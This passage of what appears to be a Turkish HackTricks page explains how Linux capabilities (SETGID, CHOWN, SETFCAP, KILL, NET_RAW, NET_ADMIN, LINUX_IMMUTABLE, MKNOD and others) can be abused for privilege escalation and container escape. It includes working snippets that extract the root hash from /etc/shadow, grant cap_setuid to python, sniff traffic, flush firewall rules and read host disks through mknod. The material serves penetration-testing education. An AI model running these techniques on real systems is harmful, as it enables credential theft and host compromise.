Bu örnekte shadow grubu taklit edildi; bu sayede `/etc/shadow` dosyasını okuyabilirsiniz:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Birleşik zincir: CAP_SETGID + CAP_CHOWN

Her iki yetenek de aynı yardımcı programda mevcutsa kullanılabilecek pratik bir zincir şöyledir:

1. EGID'yi `shadow` (veya başka bir ayrıcalıklı grup) olarak değiştirin.
2. UID'nizi ayarlamak için `/etc/shadow` üzerinde `chown` kullanırken grubu `shadow` olarak bırakın.
3. Hedef karmayı okuyup kırın veya başka bir hedefe geçiş yapın.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Bu yöntem, doğrudan tam root erişimi gerektirmez ve kimlik bilgilerini yeniden kullanarak başka hedeflere geçiş yapmak için genellikle yeterlidir.

**docker** kuruluysa, **docker grubunu** **taklit edebilir** ve [**docker soketi** ile iletişim kurup ayrıcalıkları yükseltmek için bunu kötüye kullanabilirsiniz](#writable-docker-socket).

## CAP_SETFCAP

**Bu yetenek, bir işlemin dosya yeteneklerini ayarlamasını sağlar**.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

Python bu **yeteneğe** sahipse, ayrıcalıkları root'a yükseltmek için bunu kolayca kötüye kullanabilirsiniz:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Yeni yazılan bir dosya yetenekleri kümesi, önceki kümeyi değiştirir; yardımcı program daha sonra yalnızca yeni yeteneklerle çalıştırılırsa başka bir dosyayı güncellemek için gereken `CAP_SETFCAP` yeteneğini artık korumayabilir.<sup>[[14]](#references)[[25]](#references)</sup>

[SETUID yeteneğine](linux-capabilities.md#cap_setuid) sahip olduğunuzda, ayrıcalıkları nasıl yükselteceğinizi görmek için ilgili bölüme gidebilirsiniz.

**Ortamla örnek (Docker kaçışı)**

Docker'ın belgelenmiş varsayılan yetenek kümesi **CAP_SETFCAP** içerir, ancak gerçek küme çalışma zamanı yapılandırmasına bağlıdır.<sup>[[19]](#references)</sup>
İşlem yeteneklerini şu komutla inceleyebilirsiniz:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Bu yetenek, dosya yeteneklerinin yazılmasına olanak tanır; ancak tek başına bu yetenekleri mevcut işleme vermez veya dosya çalıştırılırken uygulanan dosya, sınır kümesi ve ad alanı kurallarını devre dışı bırakmaz.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Dosyanın izin verilen yetenekleri, işlemin yetenek sınır kümesiyle kısıtlanır; dosyanın effective biti ise dosyanın izin verilen kümesinin işlemin etkin kümesine aktarılıp aktarılmayacağını belirler. Bu nedenle bir dosyaya yetenek eklemek, istenen her yeteneğin çalıştırma sırasında kullanılabilir olmasını otomatik olarak sağlamaz.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html); `/dev/mem`, `/dev/kmem` veya `/proc/kcore` erişimi, `mmap_min_addr` değerini değiştirme, `ioperm(2)` ve `iopl(2)` sistem çağrılarına ve çeşitli disk komutlarına erişim gibi bir dizi hassas işlem sağlar. `FIBMAP ioctl(2)` bu yetenek aracılığıyla da etkinleştirilir ve bu durum [geçmişte](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html) sorunlara yol açmıştır. Man sayfasına göre bu, yeteneğe sahip olan kişinin diğer aygıtlarda aygıta özgü çeşitli işlemler gerçekleştirmesine de olanak tanır.<sup>[[14]](#references)</sup>

Bu, **yetki yükseltme** ve **Docker kapsayıcısından kaçış** için kullanılabilir.<sup>[[14]](#references)</sup>

Yetenek tek başına kullanışlı bir arayüz sunmaz. Kapsayıcıdan kaçış için ayrıca erişilebilir bir ana makine aygıtı veya kaynağı, aygıt cgroup'u ve dosya sistemi izinleri ile donanıma ve çekirdeğe özgü bir teknik gerekir. Katı `/dev/mem` kısıtlamaları, çekirdek kilitlemesi, sanallaştırma, seccomp ve LSM ilkeleri genellikle genel amaçlı yolları ortadan kaldırır. Önce yeteneği ve maruz kalınan arayüzleri doğrulayın:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Onaylanmış arayüz `/dev/mem` ise, geçici bir laboratuvar ortamında, o laboratuvarın donanım haritasından seçilen bir aralığı okuyup özetini alarak sınır ötesi düğüm belleği ifşası gösterilebilir:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Aralığı tahmin etmeyin: Bazı MMIO bölgelerini okumak yan etkilere yol açabilir ve bir platformda geçerli olan bir adres başka bir platformda donanımı veya çekirdek belleğini denetleyebilir. Çekirdek belleğini değiştirmek veya aygıtı denetlemek için onaylanmış, platforma özgü bir kanıt gerekir; güvenli ve evrensel bir ham yazma örneği yoktur.

## CAP_KILL

**Bu yetenek, çekirdeğin tanımladığı durumlarda süreçlere sinyal gönderirken yapılan izin denetimlerini atlar**.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

**`python` ikili dosyasının** bu yeteneğe sahip olduğunu varsayalım. **Ayrıca bir hizmetin veya soketin yapılandırmasını** (ya da bir hizmetle ilgili herhangi bir yapılandırma dosyasını) değiştirebiliyorsanız, dosyaya arka kapı yerleştirebilirsiniz; ardından o hizmetle ilişkili süreci sonlandırıp yeni yapılandırma dosyasının arka kapınızla çalıştırılmasını bekleyebilirsiniz.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**kill ile yetki yükseltme**

kill yeteneğiniz varsa ve root olarak (veya başka bir kullanıcı olarak) çalışan bir **node programı** varsa, muhtemelen ona **SIGUSR1 sinyalini** **göndererek** **bağlanabileceğiniz bir Node hata ayıklayıcısı açmasını** sağlayabilirsiniz.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Bu yetenek, 1024'ün altındaki internet portlarına bağlanmayı sağlar.** Daha geniş kapsamlı bir yetki yükseltme hakkını doğrudan vermez.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

**`python`** bu yeteneğe sahipse herhangi bir portu dinleyebilir ve bu porttan başka herhangi bir porta bağlanabilir (bazı hizmetler belirli ayrıcalıklı portlardan bağlantı kurulmasını gerektirir).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html), süreçlerin **RAW ve PACKET soketleri oluşturmasına** olanak tanıyarak istedikleri ağ paketlerini üretip göndermelerini sağlar. Bu durum, kapsayıcılı ortamlarda paket sahteciliği, trafiğe paket ekleme ve ağ erişim denetimlerini atlama gibi güvenlik risklerine yol açabilir. Kötü niyetli kişiler bundan yararlanarak kapsayıcı yönlendirmesine müdahale edebilir veya özellikle yeterli güvenlik duvarı koruması yoksa ana makinenin ağ güvenliğini tehlikeye atabilir. Ayrıca **CAP_NET_RAW** , RAW ICMP istekleriyle ping gibi işlemleri destekler.<sup>[[14]](#references)</sup>

**Bu, uygun bir soket arayüzüyle paket yakalamayı mümkün kılabilir.** Daha geniş kapsamlı bir yetki yükseltme hakkını doğrudan vermez.<sup>[[14]](#references)</sup>

Kimlik bilgilerinin açığa çıkabileceği bir yol için, mevcut hesabın etkili yeteneklerle bir paket yakalama aracını çalıştırabildiğini, ilgili trafiğin ağ ad alanında görülebilen bir arayüzden geçtiğini ve kimlik doğrulama bilgilerinin düz metin olarak gönderildiğini de doğrulayın. Örneğin, şifrelenmemiş HTTP üzerinden gönderilen HTTP Basic kimlik bilgileri, yakalama aracı bu arayüze erişebiliyorsa loopback trafiğinde görülebilir. Başka bir hesaba geçiş için yakalanan kimlik bilgilerinin başka bir kimlikle de çalışması gerekir; bir dosya yeteneğinin bulunması veya oturum açma isteğinin görülmesi tek başına parolanın yeniden kullanıldığını kanıtlamaz.

Kablosuz bir ana bilgisayarda, etkili `CAP_NET_RAW` yetkisine sahip `reaver` gibi çalıştırılabilir bir WPS denetim aracı ve `iw dev` aracılığıyla görülebilen bir AP ile monitör modu arayüzünün bulunması, inceleme açısından başka bir ipucudur. Bu, kullanılabilir bir ayrıcalık yükseltme olanağının **kanıtı değildir** : AP, etkili bir kilitleme olmaksızın WPS PIN kimlik doğrulamasını sunmalı, kablosuz arayüzden erişilebilir olmalı ve bir PSK açığa çıkarmalıdır; ana bilgisayar ayrıcalıkları yalnızca bu PSK bir hesapta yeniden kullanılıyorsa değişir. Pasif numaralandırma, arayüz modlarını ve yeteneklerini bildirmeli; yoklama paketleri göndermemeli veya PIN denememelidir. WPS PIN zafiyeti için [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755)'e, aracın davranışı için [Reaver'ın proje belgelerine](https://github.com/shift/reaver-wps) bakın.

**İkili dosyayla örnek**

**`tcpdump`** ikili dosyası bu yeteneğe sahipse ağ bilgilerini yakalamak için onu kullanabilirsiniz.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

**Ortam** bu yeteneği sağlıyorsa, **`tcpdump`** trafiği koklamak için de kullanılabilir.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek 2**

Aşağıdaki örnek, "**lo**" (**localhost**) arayüzünün trafiğini yakalamak için kullanışlı olabilecek **`python2`** kodudur. Kod, [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com) içindeki "_The Basics: CAP-NET_BIND + NET_RAW_" laboratuvarındandır.<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html), sahibine geçerli ağ ad alanındaki güvenlik duvarı ayarları, yönlendirme tabloları, soket izinleri ve ağ arayüzü ayarları dâhil olmak üzere **ağ yapılandırmalarını değiştirme** gücü verir. Ayrıca bu ad alanındaki bir arayüzde karışık modu etkinleştirebilir; bu, o arayüze teslim edilen trafiği açığa çıkarabilir ancak tek başına diğer ağ ad alanlarındaki rastgele arayüzleri koklamaya izin vermez.<sup>[[14]](#references)</sup>

Bu işlemler sürecin **geçerli ağ ad alanını** etkiler. Ana makinenin ağ durumu üzerinde denetim için `--network=host`, Kubernetes'te `hostNetwork: true` veya ayrı bir ad alanına giriş ilkeli gerekir. `CAP_NET_RAW` tek başına genel amaçlı bir ana makine kabuğu sağlamaz, ancak belgelenmiş, protokole özgü bir kaçışta yer almıştır: geçmişteki bir GCE zinciri; kök ayrıcalığını, ana makinenin ağ ad alanını, `CAP_NET_ADMIN` ve `CAP_NET_RAW` yeteneklerini, şifresiz meta veri trafiğini ve SSH anahtarı eklemek için yarışa açık bir konuk aracısı isteğini birleştirmiştir. Önkoşulların tamamı ve modern HTTPS meta veri uyarıları için [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) sayfasına bakın.

**İkili dosyayla örnek**

**python ikili dosyasının** bu yeteneklere sahip olduğunu varsayalım.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Bu yetenek, değişmez ve yalnızca eklemeye izin verenler gibi inode bayraklarının değiştirilmesine olanak tanır.** Doğrudan daha geniş ayrıcalıkların yükseltilmesini sağlamaz.<sup>[[14]](#references)</sup>

**İkili dosyayla örnek**

Bir dosyanın değişmez olduğunu ve python'ın bu yeteneğe sahip olduğunu fark ederseniz, **değişmez özniteliğini kaldırıp dosyanın değiştirilebilir olmasını sağlayabilirsiniz:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

`FS_IOC_GETFLAGS` ve `FS_IOC_SETFLAGS` işlemleri inode bayraklarını okur ve günceller; `FS_IMMUTABLE_FL`, bu örnekte temizlenen değişmez bayrağıdır.<sup>[[27]](#references)</sup>

> [!TIP]
> Bu değişmez özniteliğin genellikle şu komutla ayarlanıp kaldırıldığını unutmayın:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html), `chroot(2)` sistem çağrısının yürütülmesini sağlar; bu çağrı, bilinen teknikler kullanılarak zayıf biçimde yapılandırılmış bir `chroot(2)` hapishanesinden kaçışa olanak tanıyabilir.<sup>[[11]](#references)[[14]](#references)</sup>

Bu, **chroot hapishanesinden kaçış yeteneğidir; tek başına kapsayıcıdan ana makineye kaçış değildir**. Ana makinenin dosya sistemini açığa çıkarmaz ve izinlerini de aşmaz. Ana makinenin kök dosya sistemi zaten bağlanmışsa veya `/proc/<pid>/root` üzerinden erişilebiliyorsa, `chroot()` yalnızca bu mevcut ağacı sürecin yol adı kökü yapar. Bağlama ad alanlarını `setns(2)` ile değiştirmek için arayan sürecin kullanıcı ad alanında hem `CAP_SYS_CHROOT` hem de `CAP_SYS_ADMIN` ve hedef bağlama ad alanının sahibi olan kullanıcı ad alanında `CAP_SYS_ADMIN` gerekir.<sup>[[14]](#references)</sup>

- [Çeşitli chroot çözümlerinden nasıl kaçılır](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: chroot kaçış aracı](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html), `LINUX_REBOOT_CMD_RESTART2` gibi komutlar da dâhil olmak üzere, sistemi yeniden başlatmak için `reboot(2)` sistem çağrısının yürütülmesine izin verir; ayrıca yeni veya imzalı çökme çekirdeklerini yüklemek için `kexec_load(2)` ve Linux 3.17'den itibaren sırasıyla `kexec_file_load(2)` çağrılarını da etkinleştirir.<sup>[[14]](#references)</sup>

Özel bir PID ad alanında desteklenen bir `reboot()` isteği, ana makineyi yeniden başlatmak yerine o ad alanının init sürecini sonlandırır. Bu nedenle ana makinenin yeniden başlatılabilmesi için genellikle ana makinenin PID ad alanını paylaşarak ilk PID ad alanında bulunmak gerekir. Kexec tabanlı bir ele geçirme için ayrıca uyumlu bir imaj, kullanılabilir bir sistem çağrısı ve izin verici bir kilitleme ile imza ilkesi gerekir. Bu yeteneği doğrulamak amacıyla paylaşılan bir ana makinede bu işlemlerden hiçbirini başlatmayın:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html), Linux 2.6.37'de daha kapsamlı olan **CAP_SYS_ADMIN** 'den ayrılarak özellikle `syslog(2)` çağrısını kullanma yetkisi vermek üzere oluşturulmuştur. Bu yetenek, çekirdek adreslerinin açığa çıkmasını denetleyen `kptr_restrict` ayarı 1 olduğunda, `/proc` ve benzeri arayüzler üzerinden çekirdek adreslerini görüntülemeyi sağlar. Linux 2.6.39'dan beri `kptr_restrict` için varsayılan değer 0'dır; bu, çekirdek adreslerinin açığa çıktığı anlamına gelir. Ancak birçok dağıtım, güvenlik nedeniyle bu değeri 1 (adresleri uid 0 dışındakilerden gizle) veya 2 (adresleri her zaman gizle) olarak ayarlar.<sup>[[14]](#references)</sup>

Ayrıca **CAP_SYSLOG** , `dmesg_restrict` değeri 1 olduğunda `dmesg` çıktısına erişmeyi sağlar. Bu değişikliklere rağmen **CAP_SYS_ADMIN** , tarihsel nedenlerle `syslog` işlemlerini gerçekleştirme yetkisini korur.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html), `mknod` sistem çağrısının işlevselliğini normal dosyalar, FIFO'lar (adlandırılmış kanallar) veya UNIX etki alanı soketleri oluşturmanın ötesine taşır. Özellikle şunları içeren özel dosyaların oluşturulmasına izin verir:<sup>[[14]](#references)</sup>

- **S_IFCHR**: Terminal gibi aygıtları temsil eden karakter özel dosyaları.
- **S_IFBLK**: Disk gibi aygıtları temsil eden blok özel dosyaları.

Bu yetenek, karakter veya blok aygıtları dâhil olmak üzere aygıt dosyaları oluşturması gereken süreçler için kullanışlıdır.<sup>[[14]](#references)</sup>

Docker'ın belgelenmiş varsayılan yetenek kümesine dâhildir; her dağıtımın aynı varsayılanları kullandığını varsaymak yerine gerçek çalışma zamanı yapılandırmasını doğrulayın ([Moby varsayılan yetenek listesi](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Bir kapsayıcıdan kaçış için `CAP_MKNOD`, gerçek bir ana makine aygıtına yönelik eksik bir başvuru oluşturabilir; ancak aygıtın kendisini **oluşturmaz** ve aygıt cgroup'unu **aşmaz** . Kaçışın gerçekleşmesi için gerekenlerin tümü:

1. Aygıt oluşturma ad alanlarına özgü olmadığından, ilk kullanıcı ad alanında etkin `CAP_MKNOD`.
2. Gerçek bir ana makine aygıtı için doğru blok veya karakter aygıtı türü ve büyük/küçük numaraları.
3. Bu aygıtı açmak için aygıt cgroup'u izni.
4. Dosya sistemini tanıyan uyumlu bir okuyucu veya bir blok dosya sistemini bağlamak için `CAP_SYS_ADMIN`.
5. Düğümü oluşturmak ve kullanmak için dosya sistemi ve LSM izinleri.

Gerçek büyük/küçük numaraları `252:1` olan, ext ailesinden bir laboratuvar blok aygıtında salt okunur doğrulama şöyledir:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Sayıları `/sys/class/block/<device>/dev` tarafından bildirilenlerle değiştirin. Düğümü oluşturma başarılı olur ancak açma işlemi `Operation not permitted` hatası verirse aygıt cgroup'u erişimi hâlâ engelliyor demektir. Bu, açık bir aygıt izni olmaksızın yalnızca Docker'ın varsayılan `CAP_MKNOD` özelliğine sahip bir kapsayıcıda normal sonuçtur.

Doğrudan kapsayıcı aygıt erişimiyle karıştırılmaması gereken, farklı bir **iki dayanaklı yerel ayrıcalık yükseltme** tekniği de vardır. İlk kullanıcı ad alanını paylaşan bir kapsayıcıdaki root işlemi bir blok aygıtı düğümü oluşturabilir; ana makinedeki eşleşen UID'ye sahip ayrıcalıksız bir kabuk ise bu düğümü `/proc/<container-pid>/root` üzerinden açabilir. Açma işlemi daha sonra ana makine kabuğunun cgroup'u kapsamında değerlendirilir; bu nedenle kapsayıcının aygıt cgroup'u engellemesi artık aygıtı korumaz.<sup>[[7]](#references)</sup>

Kapsayıcının içinde düğümü oluşturun ve mevcut ana makine dayanağının UID'siyle çalışan bir işlemi etkin durumda bırakın:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Bu UID'ye sahip mevcut ana makine kabuğundan uyuyan kapsayıcı işleminin ana makine PID'sini belirleyin ve aygıtın yolu olarak onun procfs kök dizinini kullanın:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Bu zincir için her iki dayanak, kimlik eşlemeli veya paylaşılan bir kullanıcı ad alanı, hedef `/proc/<pid>/root` üzerinden geçiş izni, doğru büyük/küçük numaralara sahip gerçek bir aygıt ve açmaya izin veren bir dış cgroup gerekir. `hidepid`, ptrace erişim kuralları, bir LSM, dosya sistemi uyumsuzluğu veya kullanıcı ad alanı yeniden eşlemesi bu zinciri bozabilir. Tarihsel teknik özellikle, `/proc/<pid>/root` öğesinin *kapsayıcının* aygıt cgroup'u kısıtlamasını nasıl aşabildiğini açıkladığı için önemlidir; `CAP_MKNOD` özelliğinin tek başına normal biçimde yalıtılmış bir kapsayıcıdan kaçış sağladığı anlamına gelmez.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Dosya yeteneklerini destekleyen güncel Linux çekirdeklerinde **`CAP_SETPCAP`** , bir iş parçacığının sınır kümesindeki yetenekleri devralınabilir kümesine eklemesine, sınır kümesinden yetenekleri çıkarmasına ve güvenlik bitlerini değiştirmesine olanak tanır. Bir işlemin başka bir işleme keyfî biçimde yetenek vermesine izin vermez; bu davranış yalnızca dosya yeteneği desteği olmayan 2.6.25 öncesi çekirdeklerde geçerlidir.<sup>[[14]](#references)</sup>

`capset()` sistem çağrısı, bir iş parçacığının kendi etkin, izin verilen ve devralınabilir kümelerini ayarlayabilir; ancak yeni izin verilen küme mevcut izin verilen kümenin dışındaki yetenekleri içeremez ve devralınabilir kümedeki güncellemeler çekirdek kısıtlamalarına tabidir.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [AttackDefense (Pentester Academy) - Linux yetenekleriyle ayrıcalık yükseltme laboratuvarları](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux'ta ayrıcalık yükseltme](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux Kapsayıcılarının Temelleri: Yetenekler](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux yeteneklerine giriş](https://linux-audit.com/linux-capabilities-101/)
- [5] [Linux Yeteneklerinden Yararlanma](https://www.linuxjournal.com/article/5737)
- [6] [Aşırı Yetkiler](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [/proc/pid/root üzerinden bağlama ad alanlarına erişimin kötüye kullanılması](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux Yetenekleri: Neden Varlar ve Nasıl Çalışırlar](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Linux'ta Yetenekleri Anlamak](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [ptrace'e izin veriliyorsa seccomp'u aşmaya yönelik PoC](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Çeşitli chroot çözümlerinden nasıl kaçılır](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - Sebastian Krahmer'in orijinal CAP_DAC_READ_SEARCH Docker kaçış istismarı](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu kılavuz sayfası](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Container'ları çalıştırma - Docker Belgeleri](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
